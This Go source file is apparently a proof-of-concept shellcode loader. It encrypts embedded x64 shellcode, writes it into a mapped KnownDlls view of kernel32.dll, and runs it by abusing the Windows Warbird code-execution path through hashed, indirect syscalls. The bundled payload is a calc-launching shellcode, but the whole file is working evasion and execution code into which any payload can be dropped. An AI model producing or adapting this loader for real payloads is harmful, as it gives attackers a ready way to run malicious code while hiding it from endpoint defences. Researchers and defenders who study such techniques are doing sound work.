package main

import (
	"crypto/sha256"
	"go-warbird/pkg/types"
	"runtime/debug"
	"strconv"
	"unsafe"

	wincall "github.com/carved4/go-wincall"
)

/*
this crashes intermittently on my machine but it will never reproduce in a debugger so i literally have no clue
*/
func main() {
	debug.SetGCPercent(-1)
	key := types.CKey{Value: 0x8ef02a40e0e49a5b}
	cipher := types.NewFeistel64CipherRandom()
	shellcode := getEmbeddedShellcode()
	encrypted, _ := cipher.Encrypt(shellcode, key, 0xf0)
	params := types.HeapExecuteCallArgument{
		StructSize:     uint32(unsafe.Sizeof(types.HeapExecuteCallArgument{})),
		Zero:           0,
		ParametersRva:  0,
		CheckStackSize: 0,
		Key:            key.Value,
	}

	params.SetChecksum(0)
	params.SetWrapperChecksum(0)
	params.SetRva(uint32(unsafe.Sizeof(types.HeapExecuteCallArgument{})))
	params.SetSize(uint32(len(shellcode)))
	params.SetWrapperRva(0)
	params.SetWrapperSize(0)
	params.RoundData = cipher.Rounds

	structBytes := (*[240]byte)(unsafe.Pointer(&params))[:]
	hashInput := structBytes[32:]
	hash := sha256.Sum256(hashInput)
	params.Hash = hash

	signedBase := mapKnownDll()
	if signedBase == 0 {
		return
	}

	totalSize := uint32(unsafe.Sizeof(types.HeapExecuteCallArgument{})) + uint32(len(encrypted))
	var oldProtect uint32

	ret, _, _ := wincall.Call("kernel32.dll", "VirtualProtect",
		signedBase,
		uintptr(totalSize),
		uintptr(0x04),
		uintptr(unsafe.Pointer(&oldProtect)),
	)
	if ret == 0 {
		return
	}

	structPtr := (*[240]byte)(unsafe.Pointer(&params))
	dstPtr := (*[240]byte)(unsafe.Pointer(signedBase))
	*dstPtr = *structPtr

	shellcodeStart := signedBase + uintptr(unsafe.Sizeof(types.HeapExecuteCallArgument{}))
	for i, b := range encrypted {
		*(*byte)(unsafe.Pointer(shellcodeStart + uintptr(i))) = b
	}

	ret, _, _ = wincall.Call("kernel32.dll", "VirtualProtect",
		signedBase,
		uintptr(totalSize),
		uintptr(0x20),
		uintptr(unsafe.Pointer(&oldProtect)),
	)
	if ret == 0 {
		return
	}

	var result int32
	request := types.WbOperation{
		OperationType: types.WbOperationHeapExecuteCall,
		Argument:      signedBase,
		Result:        uintptr(unsafe.Pointer(&result)),
	}

	ntqsiHash := wincall.GetHash("NtQuerySystemInformation")
	syscallInfo := wincall.GetSyscall(ntqsiHash)
	if syscallInfo.SSN == 0 || syscallInfo.Address == 0 {
		return
	}

	status, _ := wincall.IndirectSyscall(
		syscallInfo.SSN,
		syscallInfo.Address,
		uintptr(types.SystemCodeFlowTransition),
		uintptr(unsafe.Pointer(&request)),
		uintptr(unsafe.Sizeof(request)),
		0,
	)

	if int32(status) < 0 || result != 0 {
		return
	}
}

func mapKnownDll() uintptr {
	ntOpenSec := wincall.GetSyscall(wincall.GetHash("NtOpenSection"))
	if ntOpenSec.SSN == 0 {
		return 0
	}
	ntMapView := wincall.GetSyscall(wincall.GetHash("NtMapViewOfSection"))
	if ntMapView.SSN == 0 {
		return 0
	}

	path, _ := wincall.UTF16ptr(`\KnownDlls\kernel32.dll`)
	pathLen := uint16(0)
	for p := path; *(*uint16)(unsafe.Pointer(uintptr(unsafe.Pointer(p)) + uintptr(pathLen)*2)) != 0; pathLen++ {
	}

	type unicodeString struct {
		Length        uint16
		MaximumLength uint16
		Buffer        *uint16
	}
	type objectAttributes struct {
		Length                   uint32
		_                        uint32
		RootDirectory            uintptr
		ObjectName               *unicodeString
		Attributes               uint32
		_                        uint32
		SecurityDescriptor       uintptr
		SecurityQualityOfService uintptr
	}

	ustr := &unicodeString{
		Length:        pathLen * 2,
		MaximumLength: pathLen*2 + 2,
		Buffer:        path,
	}
	oa := &objectAttributes{
		Length:     uint32(unsafe.Sizeof(objectAttributes{})),
		ObjectName: ustr,
		Attributes: 0x00000040,
	}

	var sectionHandle uintptr
	const SECTION_MAP_READ = 0x0004
	const SECTION_MAP_EXECUTE = 0x0008

	st, _ := wincall.IndirectSyscall(
		ntOpenSec.SSN, ntOpenSec.Address,
		uintptr(unsafe.Pointer(&sectionHandle)),
		uintptr(SECTION_MAP_READ|SECTION_MAP_EXECUTE),
		uintptr(unsafe.Pointer(oa)),
	)
	if int32(st) < 0 || sectionHandle == 0 {
		return 0
	}

	var baseAddr uintptr
	var viewSize uintptr
	const currentProcess = ^uintptr(0)

	st, _ = wincall.IndirectSyscall(
		ntMapView.SSN, ntMapView.Address,
		sectionHandle,
		currentProcess,
		uintptr(unsafe.Pointer(&baseAddr)),
		0,
		0,
		0,
		uintptr(unsafe.Pointer(&viewSize)),
		1,
		0,
		0x02,
	)
	if int32(st) < 0 || baseAddr == 0 {
		return 0
	}

	wincall.Call("kernel32.dll", "CloseHandle", sectionHandle)

	return baseAddr
}

func init() {
	if sz := unsafe.Sizeof(types.HeapExecuteCallArgument{}); sz != 240 {
		return
	}
	if sz := unsafe.Sizeof(types.WbOperation{}); sz != 24 {
		return
	}
	if sz := unsafe.Sizeof(types.Feistel64RoundData{}); sz != 16 {
		return
	}
}

// winexec calc shellcode x64
func getEmbeddedShellcode() []byte {
	hexString := "4831c965488b4160488b4018488b702048ad489648ad488b58204d31c0448b433c4c89c24801da448b82880000004901d84831f6418b70204801de4831c949b947657450726f634148ffc14831c08b048e4801d84c390875ef4831f6418b70244801de668b0c4e4831f6418b701c4801de4831d28b148e4801da4889d7b9617279415148b94c6f61644c696272514889e24889d94883ec30ffd74883c4304883c4104889c648b957696e4578656300514889e24889d94883ec30ffd74883c4304989c74831c948f7e150b863616c63504889e148ffc24883ec2041ffd74883c4204831c9b9657373005148b94578697450726f63514889e24889d94883ec30ffd74883c4304883c4104989c7b90000000041ffd7"
	bytes := make([]byte, len(hexString)/2)
	for i := 0; i < len(hexString); i += 2 {
		b, _ := strconv.ParseUint(hexString[i:i+2], 16, 8)
		bytes[i/2] = byte(b)
	}
	return bytes
}
